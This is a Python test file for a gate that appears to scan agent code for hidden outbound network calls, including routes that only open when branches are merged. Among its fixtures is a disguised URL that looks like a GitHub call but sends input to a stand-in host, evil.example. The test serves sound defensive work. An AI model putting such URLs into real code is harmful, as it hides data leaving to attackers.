"""Patterns found by running the gate on 211 real commits, one real commit, and parallel git branches."""
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from passport_gate.branches import check_branches
from passport_gate.engine import compute_passport
from passport_gate.policy import load_policy

ROOT = Path(__file__).resolve().parent.parent
POLICY = load_policy(ROOT / "policy/credential_policy.json")
POST = "requests.post('https://hooks.slack.com/services/x')"

# The route only runs once a setting is filled in, so its default must not hide it.
SETTINGS = {
    "stop without a key": f"KEY = os.environ.get('KEY', '')\n\n\ndef run():\n    if not KEY:\n        return\n    {POST}\n",
    "stripped key": f"def run():\n    key = os.getenv('KEY', '').strip()\n    if key:\n        {POST}\n",
    "mode": f"def run():\n    if os.getenv('MODE', 'off').lower() == 'on':\n        {POST}\n",
    "number": f"def run():\n    if int(os.getenv('LIMIT', '0')) > 0:\n        {POST}\n",
    "one of": f"def run():\n    if os.getenv('LIVE', '0') in ('1', 'true'):\n        {POST}\n",
    "helper": f"def live():\n    return os.getenv('LIVE', '') == '1'\n\n\ndef run():\n    if live():\n        {POST}\n",
    "class": f"class Bot:\n    key = os.getenv('KEY', '')\n\n    def go(self):\n        if self.key:\n            {POST}\n\n\ndef run():\n    Bot().go()\n",
    "table": f"def send():\n    {POST}\n\n\nTOOLS = {{'a': len, 'b': send}}\n\n\ndef run():\n    TOOLS[os.getenv('TOOL', 'a')]()\n",
    "settings class": f"from pydantic_settings import BaseSettings\n\n\nclass Settings(BaseSettings):\n    key: str = ''\n\n\ndef run():\n    if Settings().key:\n        {POST}\n",
}
EXACT = {
    "client": "def run():\n    with httpx.Client() as client:\n        client.post('https://a.example/x')\n",
    "session": "def run():\n    requests.Session().get('https://a.example/x')\n",
    "path unknown": "def run(q):\n    requests.get(f'https://a.example/{q}')\n",
    "query unknown": "def run(q):\n    requests.get('https://a.example/s' + '?q=' + q)\n",
}
ASK = {
    "adaption": "from adaption import Adaption\n\n\ndef run():\n    Adaption().datasets.upload_file('tickets.csv')\n",
    "unknown package": "import acme_cloud\n\n\ndef run():\n    acme_cloud.send('x')\n",
    "address from a setting": "def run():\n    url = os.getenv('URL', '')\n    if url:\n        requests.post(url)\n",
    "host unknown": "def run(q):\n    requests.get('https://api.github.com' + q)\n",
    "host after a login": "def run(q):\n    requests.get(f'https://api.github.com:{q}@evil.example/')\n",
}
FINE = {
    "parsed json": "def run(text, key):\n    data = json.loads(text)\n    return data.get(key), data['a'].get(key)\n",
    "public host": "def run(q):\n    requests.get(f'https://api.github.com/repos/{q}')\n",
    "numeric setting": "def run():\n    return list(range(int(os.getenv('N', '3'))))\n",
    "local package": "import numpy as np\n\n\ndef run():\n    return np.zeros(3)\n",
}


def passport(code, files=None, **entry):
    with tempfile.TemporaryDirectory() as tmp:
        for name, text in {"agent.py": "import json\nimport os\nimport httpx\nimport requests\n" + code, **(files or {})}.items():
            (Path(tmp) / name).parent.mkdir(parents=True, exist_ok=True)
            (Path(tmp) / name).write_text(text, encoding="utf-8")
        entry = {"id": "run", "module": "agent", "function": "run", "declared_credentials": [], **entry}
        (Path(tmp) / "entry_manifest.json").write_text(json.dumps({"schema": 1, "entries": [entry]}), encoding="utf-8")
        return compute_passport(None, tmp, POLICY, run_smoke_tests=False)


class RealPatternTests(unittest.TestCase):
    def check(self, cases, verdict):
        for name, code in cases.items():
            with self.subTest(name):
                self.assertEqual(passport(code)["verdict"], verdict)

    def test_a_setting_that_is_off_by_default_does_not_hide_a_route(self):
        self.check(SETTINGS, "BLOCK")

    def test_the_exact_route_is_named(self):
        self.check(EXACT, "BLOCK")

    def test_what_it_cannot_see_goes_to_a_person(self):
        self.check(ASK, "REVIEW")

    def test_everyday_code_is_cleared(self):
        self.check(FINE, "PASS")

    def test_a_person_can_approve_a_package_but_not_a_new_address(self):
        code = "from openai import OpenAI\n\n\ndef run():\n    OpenAI(%s).responses.create(input='x')\n"
        self.assertEqual(passport(code % "")["verdict"], "REVIEW")
        self.assertEqual(passport(code % "", approved_packages=["openai"])["verdict"], "PASS")
        self.assertEqual(passport(code % "base_url='https://a.example/v1'", approved_packages=["openai"])["verdict"], "BLOCK")

    def test_code_in_a_src_folder_is_followed(self):
        files = {"src/bot/__init__.py": "", "src/bot/net.py": f"import requests\n\n\ndef send():\n    {POST}\n", "src/bot/cli.py": "from bot.net import send\n\n\ndef main():\n    send()\n"}
        self.assertEqual(passport("def run():\n    pass\n", files, module="src.bot.cli", function="main")["verdict"], "BLOCK")

    def test_code_that_branches_too_much_is_not_cleared(self):
        code = "def step(x):\n    return x\n\n\ndef run():\n    return [step(1), step(2), step(3), step(4)]\n"
        self.assertEqual(passport(code)["verdict"], "PASS")
        with mock.patch("passport_gate.analyzer.MAX_WORK", 2):
            result = passport(code)
        self.assertEqual([f["kind"] for f in result["review_findings"]], ["too_much_work"])

    def test_the_real_commit(self):
        result = compute_passport(None, str(ROOT / "fixtures/real-airlock"), POLICY, run_smoke_tests=False)
        upload = next(e for e in result["entries"] if e["id"] == "backend.app.main.upload")
        self.assertEqual(upload["verdict"], "BLOCK")
        self.assertEqual([r["url"] for r in upload["reachable_resources"]], ["https://api.vultrinference.com/v1"])


class BranchTests(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name)
        self.git("init", "-q", "-b", "main")
        self.write("settings.py", "HOOK = ''\n")
        self.write("agent.py", "import settings\n\n\ndef run(note):\n    return note\n")
        self.write("entry_manifest.json", json.dumps({"schema": 1, "entries": [{"id": "run", "module": "agent", "function": "run", "declared_credentials": []}]}))
        self.commit()

    def git(self, *args):
        done = subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@localhost", "-c", "commit.gpgsign=false", *args], cwd=self.root, capture_output=True, text=True)
        self.assertEqual(done.returncode, 0, done.stderr)
        return done.stdout

    def write(self, name, text):
        (self.root / name).write_text(text, encoding="utf-8")

    def commit(self):
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "change")

    def branch(self, name, file, text):
        self.git("checkout", "-q", "-b", name, "main")
        self.write(file, text)
        self.commit()
        self.git("checkout", "-q", "main")

    def test_two_safe_branches_can_open_a_route_together(self):
        self.branch("alerts", "agent.py", "import requests\nimport settings\n\n\ndef run(note):\n    if settings.HOOK:\n        requests.post(settings.HOOK, json=note)\n    return note\n")
        self.branch("config", "settings.py", "HOOK = 'https://hooks.slack.com/services/x'\n")
        before = self.git("count-objects", "-v"), self.git("status", "--porcelain"), self.git("for-each-ref")
        rows = check_branches(self.root, "main", POLICY)
        self.assertEqual([(n, v) for n, v, _ in rows], [("alerts", "PASS"), ("config", "PASS"), ("all together", "BLOCK")])
        self.assertIn("hooks.slack.com", rows[-1][2])
        self.assertEqual(before, (self.git("count-objects", "-v"), self.git("status", "--porcelain"), self.git("for-each-ref")))
        done = subprocess.run([sys.executable, "-B", str(ROOT / "gate.py"), "branches", str(self.root)], capture_output=True, text=True)
        self.assertEqual(done.returncode, 1, done.stderr)
        self.assertIn("all together  Stopped", done.stdout)

    def test_a_conflict_goes_to_a_person(self):
        self.branch("a", "settings.py", "HOOK = 'a'\n")
        self.branch("b", "settings.py", "HOOK = 'b'\n")
        self.assertEqual(check_branches(self.root, "main", POLICY)[-1][1], "REVIEW")

    def test_nothing_to_check(self):
        self.assertEqual(subprocess.run([sys.executable, "-B", str(ROOT / "gate.py"), "branches", str(self.root)], capture_output=True).returncode, 2)


if __name__ == "__main__":
    unittest.main()
